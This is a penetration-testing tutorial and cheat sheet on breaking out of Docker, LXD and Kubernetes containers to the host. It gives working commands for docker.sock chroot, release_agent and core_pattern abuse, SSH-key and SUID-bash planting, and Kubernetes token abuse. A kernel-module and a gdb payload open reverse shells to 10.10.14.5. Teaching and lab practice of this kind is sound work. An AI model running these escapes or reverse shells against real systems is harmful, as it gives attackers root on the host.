# Container Escape

#ContainerEscape #Docker #Kubernetes #LXD #Privesc #CapSysAdmin #DockerSocket #ContainerBreakout #Linux #PostExploitation

## What is this?

Breaking out of a container to the underlying host, from a shell you already have *inside* the container — regardless of how you got it (web RCE, SSH, a chained privesc). Escape is almost never a kernel 0-day; it's an **enumeration problem**: find the one thing the container was handed that it shouldn't have (a mounted Docker socket, a dangerous capability, a host bind-mount, group membership) and abuse it. Pairs with [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc|Linux Priv Esc]], [[Services/Web Services/Docker API|Docker API]], [[Services/Cloud & Data/Kubernetes|Kubernetes]]; defensive counterpart is [[Frameworks and Compliance/Container-Security|Container Security]].

---

## Tools

| Tool | Use |
|---|---|
| `capsh` / `grep Cap /proc/self/status` | Enumerate & decode the container's capability set |
| `nsenter` | Enter the host's namespaces once you have `hostPID` / a mount handle |
| [[Tools/Cloud/docker\|docker]] / [[Tools/Cloud/kubectl\|kubectl]] clients | Drive an exposed socket / API into a host-mounting container (raw `curl --unix-socket` works when neither is installed) |
| `gdb` | `CAP_SYS_PTRACE` route: call `system()` inside a host process |
| [[Tools/Scanning/linPEAS\|linPEAS]] | Auto-flags `.dockerenv`, caps, docker.sock, writable mounts |
| [deepce](https://github.com/stealthcopter/deepce) | Docker Enumeration, Escalation of Privileges and Container Escapes — one script, runs all checks below |
| [CDK](https://github.com/cdk-team/CDK) | Zero-dependency container pentest toolkit; `cdk evaluate` (enum) + `cdk run <exploit>` (release_agent, core_pattern, mount-based) |

> [!note] **Where the other container notes fit.** This note is the "I'm *inside* a container, get me out" workflow. The *exposed-daemon* angle (Docker API on `2375/2376`, or a socket you reach over the network) lives in [[Services/Web Services/Docker API|Docker API]]; the *orchestration* angle (kubelet, etcd, service-account tokens, RBAC) lives in [[Services/Cloud & Data/Kubernetes|Kubernetes]]. Start here to triage, branch out to those for depth.

---

## Am I in a container?

```bash
ls -la /.dockerenv                     # Docker marker file
ls -la /run/.containerenv              # Podman marker file
systemd-detect-virt -c                 # prints 'docker' / 'lxc' / 'podman' if containerized
cat /proc/1/cgroup                     # 'docker' / 'lxc' / 'kubepods' in the paths (cgroup v1)
cat /proc/1/environ | tr '\0' '\n' | grep -iE 'container|kube'   # container=docker/lxc, KUBERNETES_* vars
env | grep -iE 'kube|docker'
hostname                               # random 12-char hex ≈ a container ID
grep -i overlay /proc/self/mountinfo   # overlayfs root = containerized
```

> [!note] **cgroup v2** (modern hosts) collapses `/proc/1/cgroup` to a single `0::/` line, so the classic grep can come up empty. Fall back to `/.dockerenv`, `systemd-detect-virt -c`, and `mountinfo` — those still give it away.

---

## Enumerate the escape surface

One `id`, one `capsh --print`, one `mount` — then read this table top-to-bottom. The first row that matches is usually the escape. (Or just run `deepce` / `cdk evaluate` and let it do this.)

| Signal | How to check | → Escape route |
|---|---|---|
| `docker.sock` present | `ls -la /var/run/docker.sock` | [[#Docker socket exposed\|Docker socket]] → spawn a host-mounting container |
| In `docker` / `lxd` group | `id` | [[#docker / lxd group\|Group membership]] → host-FS mount |
| Privileged / `CAP_SYS_ADMIN` | `capsh --print`; AppArmor: `cat /proc/self/attr/current` | [[#Privileged container & dangerous capabilities\|Mount the host disk or `release_agent`]]. `CAP_SYS_ADMIN` under Docker's default AppArmor profile is **not enough**: `mount` is denied |
| `CAP_SYS_MODULE` | `capsh --print` | Load a kernel module that shells the host |
| `CAP_DAC_READ_SEARCH` | `capsh --print` | Read any host file (`open_by_handle_at` / "shocker") |
| `CAP_SYS_PTRACE` + `hostPID` | `capsh --print`; `ps aux` shows host processes | Inject into a host process. Needs AppArmor `unconfined` too |
| Host path bind-mounted in | `mount`, `findmnt`, `cat /proc/mounts` | Read/write host files directly (often `/`, `/root`, docker.sock, `/etc`) |
| Host disk device visible | `fdisk -l`; `ls -la /dev/sd* /dev/nvme*` | `mount` the disk + `chroot` |
| Writable host `/proc/sys` | `cat /proc/sys/kernel/core_pattern` (writable?) | `core_pattern` crash handler runs on host |
| K8s SA token | `cat /var/run/secrets/kubernetes.io/serviceaccount/token` | [[#Kubernetes pod → node\|Kubernetes]] → API → privileged pod |
| Docker Desktop VM (macOS/Windows host) | `uname -r` shows `linuxkit`; `/host_mnt` or `/run/desktop` present | [[#Docker Desktop (macOS / Windows hosts)\|Docker Desktop]]: escaping lands in a VM, then one more hop |

**Decode the capability set** (a "privileged" container has them all):

```bash
capsh --print                          # human-readable current caps
grep Cap /proc/self/status             # CapInh/CapPrm/CapEff bitmasks
capsh --decode=0x000001ffffffffff      # decode a mask → all-caps ≈ --privileged
cat /proc/self/attr/current            # 'docker-default (enforce)' vs 'unconfined' — decides most cap routes below
```

> [!important] **Caps are only half the answer: AppArmor and the cgroup namespace decide the rest.** Lab-verified 2026-12-21 (Docker on a cgroup-v2 host, kernel 7.2):
> - Docker's `docker-default` AppArmor profile **denies `mount` and cross-profile `ptrace` even when the capability is granted**. `--cap-add SYS_ADMIN` alone can't mount cgroupfs, and `--cap-add SYS_PTRACE` alone can't attach to host processes.
> - `--privileged` implies `apparmor=unconfined`, which is why "privileged" and "has the cap" behave so differently.
> - On cgroup v2, Docker gives each container a **private cgroup namespace**, so a new v1 hierarchy can't be mounted. Check with `readlink /proc/self/ns/cgroup` vs `/proc/1/ns/cgroup` under `hostPID`, or look for `CgroupnsMode` if you can inspect the container.

---

## Docker socket exposed

`/var/run/docker.sock` bind-mounted into the container = **instant root on the host** — the socket is the Docker daemon's full API, and the daemon runs as root. No `docker` group, no privileged flag needed.

```bash
# With the docker client present in the container:
docker -H unix:///var/run/docker.sock run -it -v /:/host alpine chroot /host sh
# → root shell on the host filesystem
```

```bash
# No docker client? Drive the API raw over the socket with curl.
S=/var/run/docker.sock

# 1. Which images are already on the host? create does NOT pull — an absent image
#    returns {"message":"No such image: busybox:latest"}. Use one that's listed.
curl -s --unix-socket $S http://localhost/images/json | grep -o '"RepoTags":\[[^]]*\]'
#    (none suitable + host has internet → pull: curl -s --unix-socket $S -X POST "http://localhost/images/create?fromImage=alpine&tag=latest")

# 2. Create a container that bind-mounts host / and chroots into it.
#    After `chroot /host`, host files are at their NORMAL paths: /etc/shadow, not /host/etc/shadow.
curl -s --unix-socket $S -X POST -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["chroot","/host","sh","-c","id; hostname; head -3 /etc/shadow"],
       "HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/containers/create?name=esc"
curl -s --unix-socket $S -X POST http://localhost/containers/esc/start

# 3. Read the output, then clean up
curl -s --unix-socket $S "http://localhost/containers/esc/logs?stdout=1&stderr=1" | tr -d '\000-\010'
curl -s --unix-socket $S -X DELETE "http://localhost/containers/esc?force=1"
```

Lab-verified 2026-12-21. The `id` groups come back with the **host's** names (`sudo`, `adm`), which proves the chroot landed on the host. Without `"Tty":true`, the logs are a multiplexed stream with an 8-byte header per line; the `tr` strips the binary noise. With `"Tty":true` the output is raw, but each line ends in `\r`.

> [!tip] For persistence/interactivity instead of a one-shot, create the container with `"Cmd":["chroot","/host","bash","-c","echo 'ssh-ed25519 AAAA... you@kali' >> /root/.ssh/authorized_keys"]` and then SSH straight into the host as root. Same daemon, cleaner shell.

---

## docker / lxd group

Membership in either group is root-equivalent because both let you launch a container that mounts host `/`.

```bash
id                                     # look for docker / lxd / lxc

# docker group → mount host FS
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# lxd group → import a minimal image, make it privileged, bind host / into it
# (build alpine.tar.gz on attacker: git clone github.com/saghul/lxd-alpine-builder; sudo ./build-alpine)
lxc image import ./alpine.tar.gz --alias esc
# "No storage pool found"? → lxd init --auto   (fresh lxd installs have none)
lxc init esc c1 -c security.privileged=true
lxc config device add c1 host disk source=/ path=/mnt/root recursive=true
lxc start c1 && lxc exec c1 /bin/sh
# inside: cd /mnt/root → full host FS as root
```

> [!note] **Incus** (the community LXD fork, default on newer Debian/Ubuntu) works the same way: the group is `incus-admin`, the CLI is `incus` instead of `lxc`, and the commands are identical (`incus image import`, `incus init … -c security.privileged=true`, `incus config device add …`).

---

## Privileged container & dangerous capabilities

A `--privileged` container (all caps + no device cgroup) can just mount the host disk. Individual dangerous caps each give their own path.

### Mount the host disk (privileged / `CAP_SYS_ADMIN` + device access)

```bash
fdisk -l                               # find the host disk
mkdir /mnt/host && mount /dev/sda1 /mnt/host
chroot /mnt/host                       # root on the host
```

### cgroup `release_agent` (`CAP_SYS_ADMIN`, no host disk needed)

The kernel runs a cgroup-v1 hierarchy's `release_agent` program **on the host as root** whenever a cgroup in it empties. If we can mount a v1 cgroupfs, we point `release_agent` at a script on our overlay upperdir (which *is* a real path on the host) and trigger it.

**Preconditions (all lab-verified 2026-12-21):**

| Need | Why | Default Docker gives it? |
|---|---|---|
| `CAP_SYS_ADMIN` | `mount -t cgroup` | No (`--privileged` or `--cap-add SYS_ADMIN`) |
| AppArmor `unconfined` | `docker-default` denies `mount` even with the cap → "Permission denied" | No (`--privileged` implies it) |
| Host cgroup namespace | On cgroup-v2 hosts a *new* v1 hierarchy can only be created from the host's cgroup ns. Inside Docker's default private ns you get EPERM, **even with `--privileged`** | cgroup v1 hosts: yes. cgroup v2 hosts: only with `--cgroupns=host`. Check `readlink /proc/self/ns/cgroup` against a host process's under hostPID |

```bash
# 1. Mount a v1 hierarchy. Classic PoC used a real controller (rdma/memory). On cgroup-v2 hosts
#    those controllers are bound to v2 or compiled out (kernel 7.2 Kali: "Unknown subsys name 'memory'"),
#    so use a NAMED hierarchy with no controller — release_agent still exists there:
mkdir /tmp/x && { mount -t cgroup -o rdma cgroup /tmp/x 2>/dev/null \
  || mount -t cgroup -o none,name=x cgroup /tmp/x; }
mkdir -p /tmp/x/esc && echo 1 > /tmp/x/esc/notify_on_release

# 2. Host-side path of our overlay upperdir → where the host can see files we write
host=$(sed -n 's/.*\bupperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host/exp" > /tmp/x/release_agent
printf '#!/bin/sh\nid > %s/out; hostname >> %s/out\n' "$host" "$host" > /exp && chmod +x /exp

# 3. Put a process in the cgroup and let it exit → the cgroup empties → kernel fires release_agent on the host
sh -c 'echo $$ > /tmp/x/esc/cgroup.procs'
sleep 1 && cat /out                    # uid=0(root) + the HOST's hostname

# 4. Clean up
echo > /tmp/x/release_agent; rmdir /tmp/x/esc; umount /tmp/x; rm -f /exp /out
```

> [!warning] **Read the failure message; it tells you which precondition is missing.** "Permission denied" from `mount` means AppArmor, or a private cgroup ns on a v2 host. "Unknown subsys name" means the controller isn't available; switch to `-o none,name=x`. No `upperdir=` in `/etc/mtab` means the storage driver isn't overlay; find the host path from `/proc/self/mountinfo`. **CVE-2022-0492** was the unprivileged variant (`unshare -UrmC` gave a fake `CAP_SYS_ADMIN` in a user namespace). It's fixed since kernel 5.17 (and backports): writing `release_agent` now needs `CAP_SYS_ADMIN` in the *init* user namespace. `cdk run release_agent` automates the classic PoC.

### `CAP_SYS_MODULE` → load a kernel module

Loading a module runs code in the **host kernel**. A module whose `init` calls `call_usermodehelper()` spawns a userspace command on the host as root:

```c
// esc.c — runs once at insmod time, in the host kernel
#include <linux/module.h>
#include <linux/kmod.h>
MODULE_LICENSE("GPL");
static int __init esc_init(void) {
    char *argv[] = {"/bin/bash", "-c", "bash -i >& /dev/tcp/10.10.14.5/9001 0>&1", NULL};
    char *envp[] = {"HOME=/", "PATH=/sbin:/bin:/usr/sbin:/usr/bin", NULL};
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}
static void __exit esc_exit(void) {}
module_init(esc_init);
module_exit(esc_exit);
```

```make
# Makefile — recipe lines must start with a TAB
obj-m += esc.o
all:
	make -C /lib/modules/$(KVER)/build M=$(PWD) modules
```

```bash
uname -r                                   # the HOST kernel (containers share it) — e.g. 6.8.0-45-generic
# Build where matching headers exist (container rarely has them; use a VM/box with linux-headers-<that version>):
make KVER=6.8.0-45-generic
insmod esc.ko                              # in the container, listener on 9001 first
rmmod esc                                  # afterwards — leave nothing loaded in the client's kernel
```

> [!warning] Not built here: the lab VM has no kernel headers, so this module is untested. The `vermagic` must match the host kernel **exactly**, or `insmod` refuses it ("Invalid module format"). Hosts with **Secure Boot / kernel lockdown** or `module.sig_enforce=1` reject unsigned modules outright ("Key was rejected by service"). Check with `cat /sys/kernel/security/lockdown`; it reads `[none]` when unenforced. Loading code into a client's production kernel is high-risk: get explicit sign-off before you do it.

### `CAP_DAC_READ_SEARCH` → read any host file

Bypasses all file DAC read checks. Using `open_by_handle_at()` (the classic "shocker" technique) you can brute-force host inodes and read `/etc/shadow`, root's SSH keys and so on, with no mount required. The PoC needs one file that lives on the host filesystem to anchor the handle lookup. Docker's bind-mounted `/etc/hostname`, `/etc/hosts` and `/etc/resolv.conf` are exactly that. Both `deepce` and `cdk run` carry a ready PoC. Not lab-tested here.

### `CAP_SYS_PTRACE` + shared host PID namespace → inject into a host process

`hostPID` lets you *see* host processes; `CAP_SYS_PTRACE` lets you attach to them. Both are useless under Docker's default AppArmor profile. What each combination actually allows (lab-verified 2026-12-21):

| Granted | `gdb -p <host pid>` | `nsenter --target 1 …` | `/proc/1/root` |
|---|---|---|---|
| `SYS_PTRACE` + hostPID (docker-default AppArmor) | ✗ `ptrace: Permission denied` | ✗ | ✗ |
| `SYS_PTRACE` + hostPID + `apparmor=unconfined` | ✅ | ✗ (needs `SYS_ADMIN` for `setns`) | ✅ |
| `SYS_ADMIN` + hostPID + unconfined (no `SYS_PTRACE`) | — | ✗ `can't open /proc/1/ns/ipc` | ✗ |
| `SYS_ADMIN` + `SYS_PTRACE` + hostPID + unconfined, or `--privileged --pid=host` | ✅ | ✅ | ✅ |

**Full set → just `nsenter`** into PID 1's namespaces, giving a root shell on the host:

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

**`SYS_PTRACE` without `SYS_ADMIN` → call `system()` inside a host root process with gdb.** Point gdb's sysroot at the *target's* filesystem, or it looks for libc symbols in the container's image and fails with "No symbol table is loaded":

```bash
ps -eo pid,user,comm | awk '$2=="root"'    # pick a long-lived, non-critical root process (not PID 1)
P=<pid>
gdb -p $P -batch -ex "set sysroot /proc/$P/root" -ex "file /proc/$P/exe" \
    -ex 'call (int)system("bash -c \"bash -i >& /dev/tcp/10.10.14.5/9001 0>&1\" &")'
# $1 = 0 → it ran. The trailing & keeps the target process from blocking on your shell.
```

> [!tip] No gdb in the container? Fetch a static gdb, or use a small ptrace shellcode injector. The gdb route is the most reliable because `system()` resolves itself. Calling into a process pauses it while the call runs, so avoid anything critical (sshd, dockerd, PID 1).

---

## Sensitive host mounts

Even an unprivileged container escapes trivially if it was handed the wrong mount. Check `mount` / `findmnt` for host paths.

| Mounted in | Escape |
|---|---|
| `/` or `/root` | Read/write host files directly; drop an SSH key, edit `/etc/passwd`, cron |
| A **single** host dir, rw (e.g. `/home/bob`) | You can't chroot, but container-root sets owner+mode → [[#Writable bind-mount of a single host path (you're root on the container side)\|forge a SUID-root bash / `authorized_keys`]] |
| `/var/run/docker.sock` | See [[#Docker socket exposed\|Docker socket]] |
| `/etc` | Add a root user / sudoers entry |
| Host `/proc` (rw) | `core_pattern` handler below |

**`core_pattern` crash-handler escape** — if `/proc/sys/kernel/core_pattern` is writable (host `/proc` mounted rw, or privileged), the pipe handler after a crash runs **on the host as root**:

```bash
host=$(sed -n 's/.*\bupperdir=\([^,]*\).*/\1/p' /etc/mtab)   # host-side path of our rootfs
orig=$(cat /proc/sys/kernel/core_pattern)                      # SAVE it — this is a host-wide setting

# Write the script at a CONTAINER path (/exp); tell the HOST kernel its HOST path ($host/exp).
# Its output goes to $host/out on the host, which is /out from inside the container.
printf '#!/bin/sh\nid > %s/out\n' "$host" > /exp && chmod +x /exp
echo "|$host/exp" > /proc/sys/kernel/core_pattern

# crash something in the container → kernel pipes the core to our script, as root, on the host
sleep 60 & kill -SEGV $!; sleep 2; cat /out          # uid=0(root) gid=0(root) groups=0(root)

echo "$orig" > /proc/sys/kernel/core_pattern; rm -f /exp /out   # RESTORE
```

> [!warning] **Common bug: writing the script to `"$host/exp"` from inside the container.** That path only exists on the host side, so the write fails. A `2>/dev/null` hides the failure, and the escape silently does nothing; lab-reproduced 2026-12-21. Always restore `core_pattern`. Leaving it pointed at your script breaks the host's crash handling (apport / systemd-coredump), and it re-fires every time *any* process on the host crashes. `cdk run core-pattern` does this end-to-end with a reverse shell.

### Writable bind-mount of a single host path (you're root on the container side)

The table above assumes the mount is `/`, `/etc`, or `/root` — mount the disk, `chroot`, done. The subtler and more common case: **only one host directory is bind-mounted** — often a user's home (`/home/bob`), not a system path. You can't `chroot` and there's no `/etc/passwd` to edit through it. It's still a full escape, because a **rw bind mount carries file *metadata*, not just contents** — and you are **root on the container side**, so you set ownership and mode bits that a host user can't set for themselves. Two payloads come off that one primitive:

```bash
# --- enumerate: is there an anomalous host-disk mount? ---
mount | grep -E '/dev/(sd|nvme|vd)'
# Docker ALWAYS bind-mounts these three from the host disk — they are NORMAL, ignore them:
#   /dev/sda1 on /etc/resolv.conf
#   /dev/sda1 on /etc/hostname
#   /dev/sda1 on /etc/hosts
# The finding is a host-disk mount on ANY OTHER path, e.g.:
#   /dev/sda1 on /home/bob type ext4 (rw,relatime,...)   <-- the seam
```

The host user (`bob`) can't `chown root` a file; **container-root can**, and the owner/mode cross the mount to the host side. So:

```bash
# Payload A — plant an SSH key to become that host user (no reusable password needed).
#   Read the user's NUMERIC uid off the mount itself — the container's /etc/passwd is
#   the CONTAINER's, so its names/uids need not match the host:
uid=$(stat -c '%u' /home/bob)
mkdir -p /home/bob/.ssh && echo 'ssh-ed25519 AAAA... you@kali' > /home/bob/.ssh/authorized_keys
chown -R "$uid:$uid" /home/bob/.ssh          # ownership crosses to the host
chmod 700 /home/bob/.ssh && chmod 600 /home/bob/.ssh/authorized_keys   # sshd StrictModes
# then SSH in as bob (see the gateway note below if external :22 is closed)

# Payload B — forge a SUID-root shell for that host user to run.
#   Copy bash on the HOST side (host libc), set the SUID bit from the CONTAINER side:
# on the HOST (as bob):        cp /bin/bash /home/bob/bash
# in the CONTAINER (as root):  chown root:root /home/bob/bash && chmod 4755 /home/bob/bash
# on the HOST (as bob):        /home/bob/bash -p        # -p is MANDATORY -> euid=0
```

> [!warning] **Two silent traps.** (1) `bash -p` or nothing — bash drops its effective uid when `euid != uid` unless `-p` is passed; without it the shell "works" and `id` shows the plain user. (2) `chmod root:root` + `4755`, **not** `g+s` — `g+s` sets egid 0 only. Same gotcha table as [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc#SUID / SGID Binaries|Linux Priv Esc → SUID]]. Copy bash on the **host** side — a container binary is built against a different libc and may not run on the host.

> [!tip] **The host is one hop away — through the bridge, not the internet.** The container's default gateway *is* the host (`ip route` → `default via 172.x.0.1`). SSH is frequently **open on that internal interface but firewalled off externally**, which is why your external nmap saw only the web port. Sweep the gateway from inside (`for p in 22 2222; do (echo >/dev/tcp/172.19.0.1/$p) 2>/dev/null && echo "$p open"; done`) and SSH there with the key/creds above. Note: SSH **password** auth fails from a raw reverse shell with no TTY in a way that mimics a bad credential — upgrade first (`python -c 'import pty;pty.spawn("/bin/bash")'`).

**Why this beats the generic vectors:** everything else can be hardened and this still works. When you find cgroups **ro**, `/proc/sys` **ro**, no `docker.sock`, and `/proc/kcore`/`keys`/`sched_debug` tmpfs-masked, that's **stock Docker hardening, not `--privileged`** — the generic escapes are all closed. The one thing left is a mount the operator *chose* to add. Hardened-everywhere-except-one-mount is the signature of exactly this escape.

---

## Runtime-level escapes (CVEs, not misconfig)

The routes above abuse what the container was *handed*. A separate class abuses a bug in the **runtime itself** (runc/BuildKit) — worth checking when the container looks hardened but the host is unpatched. Fingerprint the runtime version (`runc --version` if reachable, or the host's package versions post-escape) and match a public PoC.

- **Leaky Vessels — CVE-2024-21626** (runc ≤ 1.1.11, Jan 2024): a `WORKDIR` (or `docker exec --cwd`) pointing at `/proc/self/fd/<n>` leaves the process's working directory on the **host** filesystem, so the container starts with a foothold outside its rootfs → read/write host files → escape. Also travels with the BuildKit CVEs (2024-23651/23652/23653) at image-build time.
- **runc procfs/mask races — CVE-2025-31133, CVE-2025-52565, CVE-2025-52881** (disclosed Nov 2025): races around runc's masked paths, `/dev/console` and procfs writes let a malicious image or a crafted mount config redirect runc's writes to arbitrary host procfs files, such as `core_pattern` or `sysrq-trigger`, and so escape. Fixed in runc 1.2.8 / 1.3.3 / 1.4.0-rc.3, but those patches regressed: target **1.2.9 / 1.3.4 / 1.4.0**.
- **NVIDIA Container Toolkit — CVE-2024-0132** (TOCTOU, fixed 1.16.2; CDI mode not affected) and **CVE-2025-23266 "NVIDIAScape"** (OCI-hook `LD_PRELOAD`, fixed 1.17.8 / GPU Operator 25.3.1). Both let a malicious image escape on **GPU hosts**. That makes them the ones to check on AI/ML platforms (`nvidia-ctk --version` post-escape, or the GPU Operator version in-cluster).
- **runc `/proc/self/exe` overwrite — CVE-2019-5736**: when the attacker can get a `docker exec`/`attach` into a container they control, they overwrite the host's `runc` binary (via `/proc/self/exe`) → the next container start runs their code **as root on the host**. Dead on patched runtimes but survives on pinned/appliance builds.

> [!note] These need the *runtime* to be vulnerable, not just a loose config — so they're the fallback when [[#Enumerate the escape surface|enumeration]] turns up a hardened container (cgroups ro, no socket, caps dropped). Confirm the runc version before spending time here.

---

## Kubernetes pod → node

If you landed in a **pod**, the escape surface is different (service-account token, kubelet, hostPath volumes). Triage: read the SA token, check your RBAC, look for a way to schedule a privileged pod on the node.

```bash
SA=/var/run/secrets/kubernetes.io/serviceaccount
TOKEN=$(cat $SA/token); NS=$(cat $SA/namespace)          # your OWN namespace — not necessarily 'default'
curl -s --cacert $SA/ca.crt -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/$NS/pods
# can you create pods? → launch a privileged pod that nsenters the node:
kubectl auth can-i create pods -n $NS        # if kubectl is present; otherwise the curl below
```

Without `kubectl` in the pod, ask the API directly what this token may do. Use the pod's own namespace, and verify TLS with the mounted CA:

```bash
SA=/var/run/secrets/kubernetes.io/serviceaccount; NS=$(cat $SA/namespace); TOKEN=$(cat $SA/token)
curl -s --cacert $SA/ca.crt -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -X POST https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d "{\"kind\":\"SelfSubjectRulesReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"namespace\":\"$NS\"}}"
# look for verbs ["create"] on resources ["pods"] (or "*") → privileged-pod escape is on
```

Full playbook — anonymous API, kubelet `10250` exec, etcd secret dump, privileged-pod-with-`hostPID`+`nsenter`, cloud metadata from inside a pod — is in [[Services/Cloud & Data/Kubernetes|Kubernetes]].

---

## Docker Desktop (macOS / Windows hosts)

On **macOS and Windows**, Docker Desktop runs every container inside a small Linux VM (LinuxKit). Every escape above lands you in **that VM**, not on the Mac or Windows host. Spot it with `uname -r` (contains `linuxkit`) and `/host_mnt` / `/run/desktop` mounts. The second hop is what the VM shares with the host:

- **File sharing.** The user's host directories are shared into the VM: `/Users` on macOS, drive paths via `/host_mnt/c` / `/run/desktop/mnt/host/c` on Windows (WSL 2 backend). From VM-root those are the **host user's files**: SSH keys, browser profiles, `~/.aws`, cloud CLIs' tokens. That reaches the host user, not host root, but on a developer laptop that's usually the prize.
- **CVE-2025-9074** (fixed in Docker Desktop **4.44.3**): any container could reach the Engine API at `http://192.168.65.7:2375` **unauthenticated**, even with Enhanced Container Isolation on and without the "expose daemon on 2375" setting. From there, the [[#Docker socket exposed|docker.sock route]] works over TCP (`curl http://192.168.65.7:2375/version`). On Windows with WSL 2 that mounts the host's `C:` with the user's privileges. Check the Desktop version on any developer-laptop engagement.
- **Linux Docker Desktop** also uses a VM. Docker Engine installed natively on Linux does not; that's the case the rest of this note assumes.

---

## Windows containers

Rare in practice and thin compared to Linux. Windows Server (process-isolated) containers **share the host kernel**, so the surface is real but narrow; Hyper-V-isolated containers have their own kernel and are much harder.

- **Detect:** `HKLM\SYSTEM\CurrentControlSet\Control\ContainerType` in the registry, `cexecsvc.exe` running, or `wcifs.sys` / `\\.\pipe\docker_engine` present.
- **Named pipe `\\.\pipe\docker_engine`** mounted in ≈ the Linux `docker.sock` case → drive the daemon to a host-mounting container.
- **Process isolation shares the kernel** → a host kernel exploit or a symbolic-link/`wcifs` junction attack can reach host files.
- Mostly a research topic (e.g. the *Siloscape* malware, argument-injection CVE classes) rather than a routine CPTS/HTB path — treat it as an appendix and pivot to host kernel/priv-esc techniques in [[Class notes/HTB Academy/CPTS v2 (claude)/Windows Priv Esc|Windows Priv Esc]].

---

## Quick Reference

| Situation | Escape |
|---|---|
| Am I contained? | `ls /.dockerenv`; `systemd-detect-virt -c`; `cat /proc/1/cgroup` |
| Enumerate everything | `deepce` / `cdk evaluate` (or `linpeas`) |
| `docker.sock` mounted | `docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host sh` |
| `docker` group | `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` |
| `lxd` group | `lxc init esc c1 -c security.privileged=true; lxc config device add c1 h disk source=/ path=/mnt recursive=true` |
| Privileged / host disk visible | `mount /dev/sda1 /mnt/host && chroot /mnt/host` |
| One rw host dir mounted (`/home/x`) | Container-root forges owner+mode: `chown root:root x/bash && chmod 4755 x/bash` → host runs `bash -p` |
| `CAP_SYS_ADMIN`, no disk | cgroup `release_agent`: needs AppArmor unconfined, plus `--cgroupns=host` on cgroup-v2 hosts; use `-o none,name=x` |
| `CAP_SYS_MODULE` | `insmod` an LKM calling `call_usermodehelper()` (vermagic must match; lockdown blocks unsigned) |
| `CAP_DAC_READ_SEARCH` | `open_by_handle_at` file read ("shocker") |
| `hostPID` + `SYS_ADMIN` + `SYS_PTRACE` (≈ `--privileged --pid=host`) | `nsenter --target 1 --mount --uts --ipc --net --pid -- bash` |
| `hostPID` + `SYS_PTRACE` only, AppArmor unconfined | `gdb -p <root pid> -batch -ex 'set sysroot /proc/<pid>/root' -ex 'call (int)system("…")'` |
| Writable host `/proc` | script at `/exp`; `echo "\|$host/exp" > /proc/sys/kernel/core_pattern`; crash; **restore** |
| K8s pod | Read SA token → `selfsubjectrulesreviews` (or `kubectl auth can-i`) → privileged pod |
| Docker Desktop (Mac/Win) | You land in the LinuxKit VM → host user files via `/host_mnt`; Desktop < 4.44.3 → `192.168.65.7:2375` |
| Hardened, nothing above | Runtime CVEs: runc < 1.1.12 / 1.2.9 / 1.3.4, NVIDIA toolkit < 1.17.8 |

---

> [!note] **See also** — got the shell via a network-exposed daemon rather than a mount? [[Services/Web Services/Docker API|Docker API]]. Landed in a pod? [[Services/Cloud & Data/Kubernetes|Kubernetes]]. Escaping is step one of [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc|Linux Priv Esc]] once you're on the host. Defensive view: [[Frameworks and Compliance/Container-Security|Container Security]]. Index: [[Techniques/_Techniques|_Techniques]].

---

*Created: 2026-08-28*
*Updated: 2026-12-21*
*Model: claude-opus-5-5*
